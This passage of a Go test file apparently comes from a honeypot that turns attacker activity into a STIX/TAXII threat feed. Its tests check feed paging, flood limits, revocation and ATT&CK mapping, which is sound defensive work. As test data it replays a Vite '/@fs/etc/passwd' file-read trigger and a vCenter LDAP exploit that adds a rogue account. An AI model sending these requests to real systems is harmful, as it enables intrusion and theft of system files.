		if r.Code != 200 {
			t.Fatalf("%d %s", r.Code, r.Body)
		}
		json.Unmarshal(r.Body.Bytes(), &e)
		return e
	}
	all := read(do(h, root+"objects/", auth...))
	if len(all.Objects) != len(c.Feed()) || all.More {
		t.Fatalf("objects: %d of %d", len(all.Objects), len(c.Feed()))
	}
	var paged []string
	for next := ""; ; {
		r := do(h, root+"objects/?limit=4&next="+next, auth...)
		e := read(r)
		for _, o := range e.Objects {
			paged = append(paged, o["id"].(string))
		}
		if r.Header()["X-TAXII-Date-Added-First"] == nil {
			t.Fatal("no X-TAXII-Date-Added-First")
		}
		if !e.More {
			break
		}
		next = e.Next
	}
	if !slices.Equal(paged, ids(c.Feed())) {
		t.Fatalf("paged %d objects, want %d", len(paged), len(c.Feed()))
	}
	if e := read(do(h, root+"objects/?match[type]=indicator,sighting", auth...)); len(e.Objects) != 2*(5+1) { // five addresses, one user agent
		t.Fatalf("match[type]: %d", len(e.Objects))
	}
	id := all.Objects[len(all.Objects)-1]["id"].(string)
	if e := read(do(h, root+"objects/?match[id]="+id, auth...)); len(e.Objects) != 1 {
		t.Fatalf("match[id]: %d", len(e.Objects))
	}
	if e := read(do(h, root+"objects/"+id+"/", auth...)); len(e.Objects) != 1 || e.Objects[0]["id"] != id {
		t.Fatalf("get object: %v", e.Objects)
	}
	if r := do(h, root+"objects/indicator--00000000-0000-5000-8000-000000000000/", auth...); r.Code != 404 {
		t.Fatalf("unknown object: %d", r.Code)
	}
	last := do(h, root+"objects/", auth...).Header()["X-TAXII-Date-Added-Last"][0]
	if e := read(do(h, root+"objects/?added_after="+last, auth...)); len(e.Objects) != 0 {
		t.Fatalf("added_after the last: %d", len(e.Objects))
	}
	if r := do(h, root+"objects/?added_after=yesterday", auth...); r.Code != 400 {
		t.Fatalf("bad added_after: %d", r.Code)
	}
	m := read(do(h, root+"manifest/", auth...))
	if len(m.Objects) != len(all.Objects) || m.Objects[0]["media_type"] != stixType || m.Objects[0]["version"] == nil {
		t.Fatalf("manifest: %v", m.Objects)
	}
	r := do(h, "/stix/bundle.json", "Authorization", "Bearer "+feedTok)
	if r.Code != 200 || r.Header().Get("Content-Type") != stixType {
		t.Fatalf("bundle: %d %q", r.Code, r.Header().Get("Content-Type"))
	}
	checkBundle(t, r.Body.Bytes())

	// Without the token the endpoints do not exist.
	if r := do(s.Admin(admin, "", &up), "/taxii2/", bearer...); r.Code != 404 {
		t.Fatalf("feed served without its token: %d", r.Code)
	}
	// On every tarpit listener, the paths are the fake site's or a 404.
	for _, lis := range []http.Handler{s, s.Listener("winrm"), s.Listener("k8s-api"), s.Listener("kubelet")} {
		for _, p := range []string{"/taxii2/", root + "objects/", "/stix/bundle.json"} {
			r := do(lis, p, auth...)
			if b := r.Body.String(); r.Code == 200 && !strings.Contains(r.Header().Get("Content-Type"), "text/html") ||
				strings.Contains(b, "api_roots") || strings.Contains(b, "indicator--") || strings.Contains(r.Header().Get("Content-Type"), "taxii") {
				t.Fatalf("%s on a tarpit listener: %d %q %.200s", p, r.Code, r.Header().Get("Content-Type"), b)
			}
		}
	}
}

// One flooding client cannot crowd out the rest: its network's share of each kind is bounded, the
// adversary records it leaves behind go before the ones observables name, and kinds have their own caps.
func TestFeedFlood(t *testing.T) {
	c, _ := LoadIOCs("", nil)
	tr := NewTracker(DefaultBudget, nil)
	tr.IOC = c
	victim, _ := tr.Resolve(nil, "fp|11.50.0.2")
	c.See("ip", "11.50.0.2", "ssh", victim.ID, "11.50.0.2", "login", "")
	c.See("ssh", "SSH-2.0-Go", "ssh", victim.ID, "11.50.0.2", "login", "")
	c.See("ua", "Go-http-client/1.1", "http", victim.ID, "11.50.0.2", "", "")
	for i := range 3000 { // a new user agent per request: a new adversary each time, as the tracker sees it
		a, _ := tr.Resolve(nil, fmt.Sprintf("ua:junk-%d|11.60.0.1", i))
		tr.Advance(a, 1)
		c.See("ip", "11.60.0.1", "http", a.ID, "11.60.0.1", "", "")
		c.See("ua", fmt.Sprintf("junk-%d %s", i, strings.Repeat("x", 900)), "http", a.ID, "11.60.0.1", "", "")
	}
	if n := c.n["ua\x0011.60.0.0/24"]; n != iocCaps["ua"][1] {
		t.Fatalf("one network added %d user agents", n)
	}
	for i := range advMax {
		c.stage(fmt.Sprint("flood", i), 1) // adversaries no observable names
	}
	if len(c.adv) > advMax || c.adv[victim.ID] == nil || c.obs["ua\x00Go-http-client/1.1"] == nil || c.obs["ssh\x00SSH-2.0-Go"] == nil {
		t.Fatalf("the flood evicted the victim: %d adversaries", len(c.adv))
	}
	if !slices.ContainsFunc(c.Feed(), func(f feedObj) bool { return strings.Contains(string(f.raw), "Go-http-client/1.1") }) {
		t.Fatal("the victim's user agent left the feed")
	}
}

// Changing the settings every object shows makes a new version of each; an object that leaves the
// feed is sent again revoked, and a later report of the same value gets a new ID.
func TestFeedVersions(t *testing.T) {
	c, _ := LoadIOCs("", nil)
	clock := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	c.now, c.created = func() time.Time { return clock }, clock
	tr := NewTracker(DefaultBudget, nil)
	tr.IOC = c
	a, _ := tr.Resolve(nil, "fp|11.5.5.5")
	b, _ := tr.Resolve(nil, "fp|11.6.6.6")
	c.See("ip", "11.5.5.5", "smb", a.ID, "11.5.5.5", "login", "")
	c.See("ip", "11.6.6.6", "smb", b.ID, "11.6.6.6", "login", "")
	c.See("file", strings.Repeat("ab", 32), "drop", b.ID, "", "payload", "elf x86-64")
	byID := func() map[string]map[string]any {
		out := map[string]map[string]any{}
		for _, o := range checkBundle(t, must(c.Bundle())) {
			out[o["id"].(string)] = o
		}
		return out
	}
	before := byID()
	for _, o := range before {
		if o["type"] == "indicator" && o["valid_until"] == nil {
			t.Fatalf("no valid_until: %v", o["pattern"])
		}
	}
	clock = clock.Add(time.Hour)
	c.SetTLP("red")
	after := byID()
	for id, o := range after {
		if v, ok := o["modified"].(string); ok && v != stixTime(clock) && o["revoked"] == nil {
			t.Errorf("%s: modified %s after the TLP changed at %s", id, v, stixTime(clock))
		}
		if added := addedOf(c, id); added.Before(clock) {
			t.Errorf("%s: date_added %s", id, stixTime(added))
		}
	}
	// An ignored address leaves the feed revoked; the merged-away adversary's grouping too.
	ipInd := func(v string) (ids []string) {
		for id, o := range byID() {
			if o["pattern"] == "[ipv4-addr:value = '"+v+"']" {
				ids = append(ids, id)
			}
		}
		return ids
	}
	old := ipInd("11.5.5.5")
	clock = clock.Add(time.Hour)
	c.SetIgnore("11.5.5.5")
	tr.merge(a, b)
	now := byID()
	if len(old) != 1 || now[old[0]]["revoked"] != true || now[old[0]]["modified"] != stixTime(clock) {
		t.Fatalf("ignored address: %v", now[old[0]])
	}
	revoked := map[string]int{}
	for _, o := range now {
		if o["revoked"] == true {
			revoked[o["type"].(string)]++
		} else if o["type"] == "grouping" && o["modified"] != stixTime(clock) { // its members changed
			t.Errorf("grouping modified %v", o["modified"])
		}
	}
	if revoked["indicator"] != 1 || revoked["sighting"] != 1 || revoked["grouping"] != 1 { // b's, merged into a
		t.Fatalf("revoked: %v", revoked)
	}
	c.Ignore = nil // reported again: a new indicator, the revoked one stays revoked
	clock = clock.Add(time.Hour)
	c.See("ip", "11.5.5.5", "smb", a.ID, "11.5.5.5", "login", "")
	if ids := ipInd("11.5.5.5"); len(ids) != 2 || !slices.Contains(ids, old[0]) || byID()[old[0]]["revoked"] != true {
		t.Fatalf("reported again: %v", ids)
	}
}

// The admin page's whitelist withdraws an address from the feed as -feed-ignore does, and is kept
// with the store.
func TestFeedWhitelist(t *testing.T) {
	path := filepath.Join(t.TempDir(), "iocs.json")
	c, _ := LoadIOCs(path, nil)
	tr := NewTracker(DefaultBudget, nil)
	tr.IOC = c
	a, _ := tr.Resolve(nil, "fp|11.5.5.5")
	c.See("ip", "11.5.5.5", "smb", a.ID, "11.5.5.5", "login", "")
	state := func() (live, revoked int) {
		for _, o := range checkBundle(t, must(c.Bundle())) {
			if o["pattern"] == "[ipv4-addr:value = '11.5.5.5']" {
				if o["revoked"] == true {
					revoked++
				} else {
					live++
				}
			}
		}
		return live, revoked
	}
	if l, r := state(); l != 1 || r != 0 {
		t.Fatalf("before: %d live, %d revoked", l, r)
	}
	for _, bad := range []string{"", "0.0.0.0/0", "::/8", "scanner.example.net", "11.5.5.999"} {
		if c.SetWhitelisted(bad, true) == nil {
			t.Errorf("%q whitelisted", bad)
		}
	}
	if err := c.SetWhitelisted("11.5.5.0/24", true); err != nil {
		t.Fatal(err)
	}
	if l, r := state(); l != 0 || r != 1 || !c.Whitelisted([]string{"10.0.0.1", "11.5.5.5"}) || c.Whitelisted([]string{"11.5.6.5"}) {
		t.Fatalf("whitelisted: %d live, %d revoked", l, r)
	}
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	if d, err := LoadIOCs(path, nil); err != nil || fmt.Sprint(d.Whitelist()) != "[11.5.5.0/24]" {
		t.Fatalf("reloaded: %v %v", d.Whitelist(), err)
	}
	c.SetWhitelisted("11.5.5.0/24", false)
	c.See("ip", "11.5.5.5", "smb", a.ID, "11.5.5.5", "login", "")
	if l, r := state(); l != 1 || r != 1 || c.Whitelisted([]string{"11.5.5.5"}) {
		t.Fatalf("taken off: %d live, %d revoked", l, r)
	}
}

// The plug-ins' own protocols record the client's address, and its User-Agent where the protocol
// has one, under the service's name, as the web server does. Through a tunnel the address is a
// world host's: only the client string is recorded.
func TestFeedPluginServices(t *testing.T) {
	s := loadWith(t, "vcenter-vmdir")
	s.NoDelay = true
	c, err := LoadIOCs("", s.P)
	if err != nil {
		t.Fatal(err)
	}
	s.T.IOC = c
	seen := func(kind, v, svc string, a *Adversary) {
		t.Helper()
		if o := c.obs[kind+"\x00"+v]; o == nil || !slices.Equal(o.Services, []string{svc}) || !slices.Contains(o.Advs, s.T.Root(a).ID) {
			t.Errorf("%s %q on %s: %+v", kind, v, svc, o)
		}
	}
	for _, x := range []struct{ svc, ip, ua string }{{"vite", "11.40.0.1", "python-requests/2.31.0"}, {"rules", "11.40.0.2", "Go-http-client/1.1"}} {
		req, _ := http.NewRequest("GET", "/", nil)
		req.RemoteAddr = x.ip + ":40000"
		req.Header.Set("User-Agent", x.ua)
		_, a, err := s.serviceStep(s.service(x.svc), req)
		if err != nil {
			t.Fatal(x.svc, err)
		}
		seen("ip", x.ip, x.svc, a)
		seen("ua", x.ua, x.svc, a)
	}
	cs, _ := vcRecorded(t, "03-nuclei-flow-vulnerable.ldap.txt")
	cl, a := vcDial(t, s, "11.40.0.3")
	ldapRoundTrip(t, cl, cs[0], 0x61)
	seen("ip", "11.40.0.3", "vmdir", a)

	// ssh -L to the dev host's port: the connection comes from the host the tunnel leaves from
	a, _ = s.T.Resolve(nil, "ssh|11.40.0.4")
	cli, srv := net.Pipe()
	go func() {
		defer srv.Close()
		s.serviceConn(srv, a, "10.20.1.10", s.service("vite"), true)
	}()
	defer cli.Close()
	cli.SetDeadline(time.Now().Add(30 * time.Second))
	cli.Write([]byte("GET / HTTP/1.1\r\nHost: localhost:5173\r\nUser-Agent: curl/8.1.2-tunnel\r\nConnection: close\r\n\r\n"))
	if _, err := http.ReadResponse(bufio.NewReader(cli), nil); err != nil {
		t.Fatal(err)
	}
	seen("ua", "curl/8.1.2-tunnel", "vite", a)
	if o := c.obs["ip\x0010.20.1.10"]; o != nil {
		t.Errorf("the tunnel's world host was recorded: %+v", o)
	}

	// a file outside the allow list: the exploit's trigger records its technique for the feed
	req, _ := http.NewRequest("GET", "/@fs/etc/passwd?raw", nil)
	req.RemoteAddr = "11.40.0.1:40001"
	if _, a, err = s.serviceStep(s.service("vite"), req); err != nil {
		t.Fatal(err)
	}
	if x := c.adv[s.T.Root(a).ID]; x == nil || !slices.Equal(slices.Sorted(maps.Keys(x.Attack)), []string{"T1190"}) {
		t.Errorf("techniques %+v", x)
	}

	// an account added straight after the bug planted its token: the exploit's technique too
	cl, a = vcDial(t, s, "11.40.0.5")
	ldapRoundTrip(t, cl, cs[0], 0x61)
	ldapRoundTrip(t, cl, cs[1], 0x61)
	ldapRoundTrip(t, cl, proto.LDAPAddReq(4, "cn=Svc Mon,cn=Users,dc=vsphere,dc=local", []proto.LDAPAttr{{Name: "objectClass", Vals: [][]byte{[]byte("user")}},
		{Name: "sAMAccountName", Vals: [][]byte{[]byte("svcmon")}}}), 0x69)
	if x := c.adv[s.T.Root(a).ID]; x == nil || !slices.Equal(slices.Sorted(maps.Keys(x.Attack)), []string{"T1136.002", "T1190"}) {
		t.Errorf("planted token's techniques %+v", x)
	}
}

// A maze web site reached over an ssh tunnel records the ssh client's address and its User-Agent
// under maze-web, as the web server would; never a world host's address.
func TestFeedMazeWebTunnel(t *testing.T) {
	s := feedServer(t, "")
	c, w := s.T.IOC, s.P.world
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServeSSH(fromLn{ln, "11.40.0.30"}, "bwp-db01")
	for i := range 200 {
		web, _ := s.T.Resolve(nil, fmt.Sprintf("fp|11.40.1.%d", i))
		root := s.T.Root(web).ID
		site, via := "", ""
		for _, h := range append([]string{"bwp-db01"}, w.MazeNext(root, "bwp-db01")...) {
			for _, n := range w.MazeNext(root, h) {
				if _, ok := w.MazeSite(n); ok && site == "" {
					site, via = n, h
				}
			}
		}
		if site == "" {
			continue
		}
		if via != "bwp-db01" {
			web.Overlay.Reach(strings.ToLower(via)) // as an ssh hop there would
		}
		cl, err := ssh.Dial("tcp", ln.Addr().String(), &ssh.ClientConfig{User: "bwpadmin", Auth: []ssh.AuthMethod{ssh.Password(s.T.Issue(web, "ssh", "bwpadmin@bwp-db01"))},
			HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 30 * time.Second})
		if err != nil {
			t.Fatal(err)
		}
		defer cl.Close()
		fc, err := cl.Dial("tcp", site+":80")
		if err != nil {
			t.Fatal(site, err)
		}
		defer fc.Close()
		fc.Write([]byte("GET / HTTP/1.1\r\nHost: " + site + "\r\nUser-Agent: maze-tunnel-test/1.0\r\nConnection: close\r\n\r\n"))
		if _, err := http.ReadResponse(bufio.NewReader(fc), nil); err != nil {
			t.Fatal(err)
		}
		ip, ua := c.obs["ip\x0011.40.0.30"], c.obs["ua\x00maze-tunnel-test/1.0"]
		if ip == nil || !slices.Contains(ip.Services, "maze-web") || ua == nil || !slices.Equal(ua.Services, []string{"maze-web"}) {
			t.Fatalf("ip %+v, ua %+v", ip, ua)
		}
		for k := range c.obs {
			if strings.HasPrefix(k, "ip\x00") && k != "ip\x0011.40.0.30" {
				t.Errorf("recorded %q", k)
			}
		}
		return
	}
	t.Fatal("no maze web site two hops from bwp-db01")
}

// The ATT&CK techniques an adversary showed: an attack-pattern each, which each of its indicators
// indicates, all in its grouping. They go out revoked with the indicators; the attack-patterns stay.
func TestFeedAttack(t *testing.T) {
	path := filepath.Join(t.TempDir(), "iocs.json")
	c, err := LoadIOCs(path, nil)
	if err != nil {
		t.Fatal(err)
	}
	clock := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	c.now, c.created = func() time.Time { return clock }, clock
	tr := NewTracker(DefaultBudget, nil)
	tr.IOC = c
	a, _ := tr.Resolve(nil, "fp|11.5.5.5")
	c.See("ip", "11.5.5.5", "vite", a.ID, "11.5.5.5", "", "")
	c.See("ua", "sqlmap/1.7", "vite", a.ID, "11.5.5.5", "", "") // an attack tool's: a client library's is no indicator (P3-17)
	tr.Advance(a, 1)
	clock = clock.Add(time.Minute)
	shown := clock
	if _, fresh := tr.Attack(a, []string{"T1190", "T1059.004"}); len(fresh) != 2 {
		t.Fatalf("new %v", fresh)
	}
	if _, fresh := tr.Attack(a, []string{"T1190"}); len(fresh) != 0 {
		t.Fatalf("again new %v", fresh)
	}
	// one seen only from an address never reported: nothing to link its technique to
	b, _ := tr.Resolve(nil, "fp|10.1.1.1")
	c.See("ip", "10.1.1.1", "vite", b.ID, "10.1.1.1", "", "")
	tr.Advance(b, 2)
	tr.Attack(b, []string{"T1046"})

	of := func(objs []map[string]any) map[string][]map[string]any {
		m := map[string][]map[string]any{}
		for _, o := range objs {
			m[o["type"].(string)] = append(m[o["type"].(string)], o)
		}
		return m
	}

	// Two processes that build the feed from the same store (the server and -feed-export), at other
	// times and before either saved what it sent, give the objects the same created and modified: a
	// relationship's is when its indicator and the technique were both first seen.
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	built := func(at time.Time) map[string]map[string]any {
		x, err := LoadIOCs(path, nil)
		if err != nil {
			t.Fatal(err)
		}
		x.now = func() time.Time { return at }
		out := map[string]map[string]any{}
		for _, o := range checkBundle(t, must(x.Bundle())) {
			out[o["id"].(string)] = o
		}
		return out
	}
	b1, b2 := built(clock.Add(time.Hour)), built(clock.Add(2*time.Hour))
	for id, o := range b1 {
		if o["type"] != "attack-pattern" && o["type"] != "relationship" {
			continue
		}
		if b2[id] == nil || b2[id]["created"] != o["created"] || b2[id]["modified"] != o["modified"] || o["created"] != stixTime(shown) {
			t.Errorf("%s: %v, %v then %v", id, o["created"], o["modified"], b2[id])
		}
	}

	clock = clock.Add(time.Hour)
	objs := checkBundle(t, must(c.Bundle()))
	m := of(objs)
	if len(m["attack-pattern"]) != 2 || len(m["relationship"]) != 2*2 || len(m["grouping"]) != 1 {
		t.Fatalf("%d attack-patterns, %d relationships, %d groupings", len(m["attack-pattern"]), len(m["relationship"]), len(m["grouping"]))
	}
	ns := c.ns()
	for _, p := range m["attack-pattern"] {
		ref := p["external_references"].([]any)[0].(map[string]any)
		id := ref["external_id"].(string)
		want := map[string][3]string{"T1190": {"Exploit Public-Facing Application", "https://attack.mitre.org/techniques/T1190/", "initial-access"},
			"T1059.004": {"Command and Scripting Interpreter: Unix Shell", "https://attack.mitre.org/techniques/T1059/004/", "execution"}}[id]
		phase := p["kill_chain_phases"].([]any)[0].(map[string]any)
		if p["name"] != want[0] || ref["source_name"] != "mitre-attack" || ref["url"] != want[1] || phase["kill_chain_name"] != "mitre-attack" || phase["phase_name"] != want[2] {
			t.Errorf("attack-pattern %v", p)
		}
		if p["id"] != "attack-pattern--"+fmtUUID(uuid5(ns, "attack-pattern\x00"+id)) {
			t.Errorf("%s: not the sensor's ID for it: %s", id, p["id"])
		}
	}
	kind := map[string]string{}
	for _, o := range objs {
		kind[o["id"].(string)] = o["type"].(string)
	}
	refs := m["grouping"][0]["object_refs"].([]any)
	for _, r := range m["relationship"] {
		if r["relationship_type"] != "indicates" || kind[r["source_ref"].(string)] != "indicator" || kind[r["target_ref"].(string)] != "attack-pattern" {
			t.Errorf("relationship %v", r)
		}
		if !slices.Contains(refs, r["id"]) || !slices.Contains(refs, r["target_ref"]) {
			t.Errorf("the grouping lacks %s or %s", r["id"], r["target_ref"])
		}
	}
	if strings.Contains(string(must(c.Bundle())), "T1046") {
		t.Error("the unreported adversary's technique is in the feed")
	}

	// the store keeps them; one from before has none, and loads
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	c2, err := LoadIOCs(path, nil)
	if err != nil || !maps.EqualFunc(c2.adv[a.ID].Attack, map[string]time.Time{"T1190": shown, "T1059.004": shown}, time.Time.Equal) {
		t.Fatalf("reloaded: %v %+v", err, c2.adv[a.ID])
	}
	again := of(checkBundle(t, must(c2.Bundle())))
	if !slices.Equal(ids2(again["relationship"]), ids2(m["relationship"])) || !slices.Equal(ids2(again["attack-pattern"]), ids2(m["attack-pattern"])) {
		t.Error("a reloaded store made other IDs")
	}
	old := filepath.Join(t.TempDir(), "old.json")
	os.WriteFile(old, []byte(`{"created":"2026-01-02T03:04:05Z","observables":[],"adversaries":{"x":{"stage":2,"why":["login"],"last":"2026-01-02T03:04:05Z"}}}`), 0o600)
	if c3, err := LoadIOCs(old, nil); err != nil || c3.adv["x"] == nil || c3.adv["x"].Attack != nil {
		t.Fatalf("a store from before: %v", err)
	}
	var many []string
	for i := range attackMax + 8 {
		many = append(many, fmt.Sprintf("T%04d", 1000+i))
	}
	c.attack("y", many)
	if len(c.adv["y"].Attack) != attackMax {
		t.Errorf("%d techniques kept", len(c.adv["y"].Attack))
	}

	// the operator ignores the address: the relationships go out revoked, the attack-patterns stay
	c.SetIgnore("11.5.0.0/16")
	c.See("ip", "11.99.0.3", "http", "visitor", "11.99.0.3", "", "") // traffic goes on
	m = of(checkBundle(t, must(c.Bundle())))
	n := 0
	for _, r := range m["relationship"] {
		if r["revoked"] == true && r["relationship_type"] == "indicates" && r["source_ref"] != nil && r["target_ref"] != nil {
			n++
		}
	}
	if n != 4 || len(m["attack-pattern"]) != 2 || m["attack-pattern"][0]["revoked"] != nil {
		t.Errorf("%d relationships revoked; attack-patterns %v", n, m["attack-pattern"])
	}
}

// A client that polls with added_after gets a relationship whose created is older than its last
// poll: it goes out again with its indicator. An attack-pattern an older build revoked (taking it
// for a grouping) goes out revoked as an attack-pattern, and the technique gets a new ID. Past
// relMax, the adversary first seen last gets no relationships; past pubMax, the oldest revoked
// records go, never those this build revoked.
func TestFeedAttackPolls(t *testing.T) {
	c, err := LoadIOCs("", nil)
	if err != nil {
		t.Fatal(err)
	}
	clock := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	c.now, c.created = func() time.Time { return clock }, clock
	c.See("ip", "11.6.6.1", "vite", "a", "11.6.6.1", "", "")
	c.stage("a", 1)
	c.See("ip", "11.6.6.2", "vite", "b", "11.6.6.2", "", "")
	c.attack("b", []string{"T1190"}) // shown before b counted as hostile
	clock = clock.Add(time.Hour)
	var last time.Time
	poll := func() (got map[string]feedObj) {
		got = map[string]feedObj{}
		after := last
		for _, f := range c.Feed() {
			if f.added.After(after) {
				got[f.id()] = f
			}
			last = maxTime(last, f.added)
		}
		return got
	}
	typ := func(got map[string]feedObj, ty string) (l []feedObj) {
		for _, f := range got {
			if f.typ() == ty {
				l = append(l, f)
			}
		}
		return l
	}
	if got := poll(); len(typ(got, "relationship")) != 0 || len(typ(got, "indicator")) != 1 {
		t.Fatalf("first poll: %d", len(got))
	}
	clock = clock.Add(time.Hour)
	c.stage("b", 1)
	got := poll()
	if r := typ(got, "relationship"); len(r) != 1 || len(typ(got, "attack-pattern")) != 1 || !r[0].added.After(c.created) {
		t.Fatalf("second poll: %d relationships, %d attack-patterns", len(r), len(typ(got, "attack-pattern")))
	}

	// an older build revoked the attack-pattern
	c.mu.Lock()
	ns := c.ns()
	old := "attack-pattern--" + fmtUUID(uuid5(ns, "attack-pattern\x00T1190"))
	if c.pub[old] == nil {
		c.mu.Unlock()
		t.Fatal("no record of the attack-pattern")
	}
	c.pub[old].Revoked = clock
	c.dirty()
	c.mu.Unlock()
	clock = clock.Add(time.Hour)
	objs := checkBundle(t, must(c.Bundle()))
	nu := "attack-pattern--" + fmtUUID(uuid5(ns, "attack-pattern\x00T1190\x001"))
	var revoked, live, rel bool
	for _, o := range objs {
		switch {
		case o["id"] == old:
			revoked = o["revoked"] == true && o["type"] == "attack-pattern" && o["name"] == techniques["T1190"].Name
		case o["id"] == nu:
			live = o["revoked"] == nil
		case o["type"] == "relationship" && o["revoked"] == nil:
			rel = o["target_ref"] == nu
		}
	}
	if !revoked || !live || !rel {
		t.Errorf("rolled forward: revoked %v, new %v, relationship %v", revoked, live, rel)
	}

	// bounds
	defer func(p, r int) { pubMax, relMax = p, r }(pubMax, relMax)
	relMax = 1
	c.See("ip", "11.6.6.3", "vite", "a", "11.6.6.3", "", "")
	c.attack("a", []string{"T1190"})
	m := map[string]int{}
	for _, o := range checkBundle(t, must(c.Bundle())) {
		if o["revoked"] == nil {
			m[o["type"].(string)]++
		}
	}
	if m["relationship"] != 1 {
		t.Errorf("%d relationships past relMax", m["relationship"])
	}
	pubMax = 2
	clock = clock.Add(time.Hour)
	c.SetIgnore("11.6.6.0/24") // this build revokes all but the attack-pattern
	c.mu.Lock()
	c.dirty()
	c.mu.Unlock()
	gone := 0
	for _, o := range checkBundle(t, must(c.Bundle())) {
		if o["revoked"] == true {
			gone++
		}
	}
	c.mu.Lock()
	_, kept := c.pub[old]
	n := len(c.pub)
	c.dirty()
	c.mu.Unlock()
	if gone < 6 || kept || n <= pubMax { // 3 indicators, their sightings, 2 groupings, a relationship
		t.Errorf("this build's withdrawals: %d sent, %d records kept, the oldest %v", gone, n, kept)
	}
	clock = clock.Add(time.Hour)
	c.Bundle()
	c.mu.Lock()
	n = len(c.pub)
	c.mu.Unlock()
	if n != pubMax {
		t.Errorf("past pubMax: %d records", n)
	}
}

// A merge links one adversary's indicators to the other's techniques: the relationships, and an
// attack-pattern first sent then, are added after a client's last poll, though made from older
// records. An attack-pattern comes before every relationship to it. A relationship an older build
// revoked, and saved without its refs, is not sent again.
func TestFeedAttackLate(t *testing.T) {
	path := filepath.Join(t.TempDir(), "iocs.json")
	c, err := LoadIOCs(path, nil)
	if err != nil {
		t.Fatal(err)
	}
	clock := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	c.now, c.created = func() time.Time { return clock }, clock
	c.See("ip", "11.5.5.5", "vite", "a", "11.5.5.5", "", "")
	c.stage("a", 1)
	c.See("ip", "11.6.6.6", "vite", "b", "11.6.6.6", "", "")
	c.stage("b", 1)
	c.attack("b", []string{"T1190"})
	c.attack("d", []string{"T1110.001"}) // a failed logon: d is not hostile, its technique not sent
	clock = clock.Add(time.Hour)
	var last time.Time
	first := map[string]bool{}
	for _, f := range c.Feed() {
		last, first[f.id()] = maxTime(last, f.added), true
	}
	clock = clock.Add(time.Hour)
	c.merge("b", "a")
	c.merge("d", "a")
	c.See("ua", "sqlmap/1.7", "vite", "a", "11.5.5.5", "", "") // newer than the attack-patterns' first build; an attack tool's, an indicator (P3-17)
	got, rels := map[string]bool{}, 0
	for _, f := range c.Feed() {
		if f.added.After(last) {
			got[f.id()] = true
		}
	}
	for _, f := range c.Feed() {
		var o struct {
			Refs    []string `json:"object_refs"`
			Revoked bool
		}
		json.Unmarshal(f.raw, &o)
		if f.typ() != "grouping" || o.Revoked {
			continue
		}
		for _, r := range o.Refs {
			if !first[r] && !got[r] {
				t.Errorf("the grouping lists %s, which a client polling since %s never gets", r, stixTime(last))
			}
			if strings.HasPrefix(r, "relationship--") {
				rels++
			}
		}
	}
	if rels != 6 { // the two addresses' and the User-Agent's indicators to T1190 and T1110.001
		t.Errorf("%d relationships", rels)
	}

	idx := map[string]int{}
	feed := c.Feed()
	for i, f := range feed {
		idx[f.id()] = i
	}
	for i, f := range feed {
		var r struct {
			Target string `json:"target_ref"`
		}
		json.Unmarshal(f.raw, &r)
		if f.typ() == "relationship" && idx[r.Target] > i {
			t.Errorf("%s (added %s) comes before its target %s (added %s)", f.id(), stixTime(f.added), r.Target, stixTime(feed[idx[r.Target]].added))
		}
	}

	// an older build kept no relationship refs, and revoked the relationships and attack-patterns
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	var st map[string]any
	json.Unmarshal(must(os.ReadFile(path)), &st)
	for _, r := range st["published"].(map[string]any) {
		m := r.(map[string]any)
		delete(m, "src")
		delete(m, "dst")
		if m["t"] == "relationship" || m["t"] == "attack-pattern" {
			m["r"] = stixTime(clock)
		}
	}
	os.WriteFile(path, must(json.Marshal(st)), 0o600)
	c2, err := LoadIOCs(path, nil)
	if err != nil {
		t.Fatal(err)
	}
	c2.now = func() time.Time { return clock.Add(time.Hour) }
	live := 0
	for _, o := range checkBundle(t, must(c2.Bundle())) {
		if o["type"] != "relationship" {
			continue
		}
		if o["revoked"] == true {
			t.Errorf("sent again revoked: %v", o)
		} else if o["source_ref"] != "" && o["target_ref"] != "" {
			live++
		}
	}
	if live != 6 {
		t.Errorf("%d relationships under new IDs", live)
	}
}

// Past advMax, the records of adversaries that are not hostile go first: a scanner's failed logon
// pushes out no attacker.
func TestFeedTrimAdv(t *testing.T) {
	c, err := LoadIOCs("", nil)
	if err != nil {
		t.Fatal(err)
	}
	clock := time.Date(2026, 12, 1, 0, 0, 0, 0, time.UTC)
	c.now = func() time.Time { return clock }
	for i := range advMax - 1 {
		c.adv[fmt.Sprint("h", i)] = &advIOC{Stage: 1, Last: clock}
	}
	clock = clock.Add(time.Hour)
	c.attack("scanner", []string{"T1110.001"})
	c.stage("new", 1)
	if c.adv["scanner"] != nil || c.adv["new"] == nil || len(c.adv) != advMax-advMax/10+1 {
		t.Errorf("scanner %+v, new %+v, %d kept", c.adv["scanner"], c.adv["new"], len(c.adv))
	}
}

func ids2(l []map[string]any) (s []string) {
	for _, o := range l {
		s = append(s, o["id"].(string))
	}
	return slices.Sorted(slices.Values(s))
}

func addedOf(c *IOCs, id string) time.Time {
	for _, f := range c.Feed() {
		if f.id() == id {
			return f.added
		}
	}
	return time.Time{}
}

// A run is reported when its bytes were dropped or it is a profiled tool, never a host's own script
// run where it lies.
func TestFeedRuns(t *testing.T) {
	s := feedServer(t, "")
	a, _ := s.T.Resolve(nil, "fp|11.7.7.7")
	world, dropped := strings.Repeat("1", 64), strings.Repeat("2", 64)
	s.payloads(a, "bwp-db01", "linux", nil, []shell.ProgRun{{Path: "/opt/x.py", SHA256: world}})
	s.payloads(a, "bwp-db01", "linux", map[string]shell.Change{"/tmp/y.py": {Data: "#!/usr/bin/python3\n", Exe: &shell.Exe{Kind: "script"}}}, nil)
	h := sha256.Sum256([]byte("#!/usr/bin/python3\n"))
	dropped = hex.EncodeToString(h[:])
	s.payloads(a, "bwp-db01", "linux", nil, []shell.ProgRun{{Path: "/tmp/y.py", SHA256: dropped}, {Path: "", SHA256: strings.Repeat("3", 64), Tool: "linpeas"}})
	c := s.T.IOC
	if c.obs["file\x00"+world] != nil || !slices.Contains(c.obs["file\x00"+dropped].Services, "run") || c.obs["file\x00"+strings.Repeat("3", 64)] == nil {
		t.Fatalf("runs: %v", slices.Collect(maps.Keys(c.obs)))
	}
}

